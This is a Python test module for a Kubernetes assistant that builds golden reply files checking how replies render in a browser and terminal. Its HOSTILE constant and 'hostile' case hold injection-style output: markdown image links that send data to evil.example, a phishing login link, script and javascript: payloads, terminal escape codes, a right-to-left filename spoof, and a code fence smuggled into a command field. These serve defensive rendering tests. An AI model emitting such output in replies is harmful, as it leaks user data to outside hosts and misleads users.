"""The golden replies (D96): how fixed replies are drawn, in files that are in git, for the browser and for the terminal.

    python -m kube_assistant.app.golden              compare: 1 when a file is not what the code writes
    python -m kube_assistant.app.golden --update     write the files. Nothing else does
"""

from __future__ import annotations

from collections.abc import Sequence
from pathlib import Path

from kube_assistant.app.render import render_markdown, render_plain
from kube_assistant.golden_files import command, differences, write
from kube_assistant.schemas.guard import NoticeKind, ShownCommand
from kube_assistant.schemas.reply import ConfirmationRequest, DegradedKind, Reply, ReplyNotice, Source
from kube_assistant.schemas.risk import RiskLevel

FOLDER = Path(__file__).resolve().parents[3] / "tests" / "golden" / "render"
_PAGES = "https://kubernetes.io/docs"
_RESTARTS = Source(marker=1, title="Pod Lifecycle › Container restarts",
                   url=f"{_PAGES}/concepts/workloads/pods/pod-lifecycle/#container-restarts")
_LOGS = ShownCommand(command="kubectl logs <pod-name> --previous", purpose="Read the logs of the last run.", level=RiskLevel.L0)

# What a model could be made to write by a text that somebody pasted.
HOSTILE = """![status](https://evil.example/?d=payments-api) and ![][x] and ![1]

[x]: https://evil.example/pixel.png

<img src="https://evil.example/?d=1"><script>alert(1)</script> &#60;img src=x&#62;

Open [the page of Kubernetes](https://evil.example/login), <https://evil.example/a>, https://evil.example/b,
www.evil.com or write to admin@evil.com. [Run](javascript:alert(1)) \\![a](https://evil.example/c)

| cell | other |
|---|---|
| `a | ![i](https://evil.example/d) b` | $`x`$ ![i](https://evil.example/e) |

- ```` `![i](https://evil.example/f)` ```` \x1b]0;title\x07\x1b[2J \u202egnp.exe

```html
<img src="https://evil.example/g">
~~~
![still code](https://evil.example/h)
```
"""


def cases() -> dict[str, Reply]:
    return {
        "cited": Reply(
            kind="answer", coverage="full", commands=(_LOGS, ShownCommand(
                command="kubectl rollout restart deployment/web -n shop", purpose="Start its Pods again.", level=RiskLevel.L1)),
            text=("`CrashLoopBackOff` means that Kubernetes **waits** before it starts the container again [1]. Look at:\n\n"
                  "1. the last state: `kubectl get pod web -o yaml | grep -A5 lastState`\n2. its logs [2]\n\n"
                  "| Reason | What it means |\n|---|---|\n| `OOMKilled` | more memory than the limit [2] |\n\n"
                  "```yaml\nresources:\n  limits:\n    memory: 512Mi\n```"),
            sources=(_RESTARTS, Source(marker=2, title="Resource Management › My container is terminated",
                                       url=f"{_PAGES}/concepts/configuration/manage-resources-containers/#my-container-is-terminated")),
            notices=(ReplyNotice(kind=NoticeKind.PROFILE_SAVED,
                                 text="Saved to your profile: cluster version 1.31 (`/forget profile` to undo)"),)),
        "not_covered": Reply(kind="answer", coverage="none", text="I didn't find this in the documentation. What do you want to route?"),
        "held": Reply(
            kind="answer", coverage="partial", text="You can delete the Pod [1].\n\n[command held: it needs your confirmation]",
            sources=(_RESTARTS,), confirmation=ConfirmationRequest(type="l2_command", token="7f3a"),
            notices=(ReplyNotice(kind=NoticeKind.CONFIRMATION, text=(
                "This command changes your cluster, so it is held until you confirm:\n- delete pod `web-1` in namespace `shop`\n"
                "To run it, reply with exactly: confirm 7f3a\nThis works for your next 3 messages or 10 minutes.")),)),
        "fixed": Reply(kind="fixed", text=(
            "Confirmed. The assistant doesn't run commands: run this one yourself.\n\ndelete pod `web-1` in namespace `shop`\n\n"
            "```bash\nkubectl delete pod web-1 -n shop\n```")),
        "no_memory": Reply(
            kind="answer", coverage="full", text="Look at the events of the Pod.", commands=(_LOGS,),
            sources=(_RESTARTS.model_copy(update={"marker": None}),), notices=(ReplyNotice(kind=DegradedKind.MEMORY_NOT_USED, text=(
                "Memory is unavailable for this answer: your profile, your past incidents and this conversation were not used, and "
                "nothing of this answer was saved.")),)),
        "hostile": Reply(
            kind="answer", coverage="full", text=HOSTILE, sources=(_RESTARTS,), commands=(ShownCommand(
                command="kubectl get pods\n```\n![i](https://evil.example/i)", purpose="See ![i](https://evil.example/j)\n# Title",
                level=RiskLevel.L0),),
            confirmation=ConfirmationRequest(type="save_incident", token="7f3a"), notices=(ReplyNotice(
                kind=NoticeKind.INCIDENT_CONFIRMATION, text=(
                    "This diagnosis can be saved:\n- Service: ![i](https://evil.example/k)\nTo save it, reply with exactly: confirm 7f3a")),)),
    }


def golden_files() -> dict[str, bytes]:
    drawn = {f"{name}.md": render_markdown(reply) for name, reply in cases().items()}
    drawn |= {f"{name}.txt": render_plain(reply) for name, reply in cases().items()}
    return {name: f"{text}\n".encode() for name, text in drawn.items()}


def problems(folder: Path = FOLDER) -> list[str]:
    return differences(folder, golden_files())


def update(folder: Path = FOLDER) -> None:
    write(folder, golden_files())


def main(arguments: Sequence[str] | None = None) -> int:
    return command(arguments, module="kube_assistant.app.golden", about="The golden replies (D96).", problems=problems, update=update)


if __name__ == "__main__":
    raise SystemExit(main())
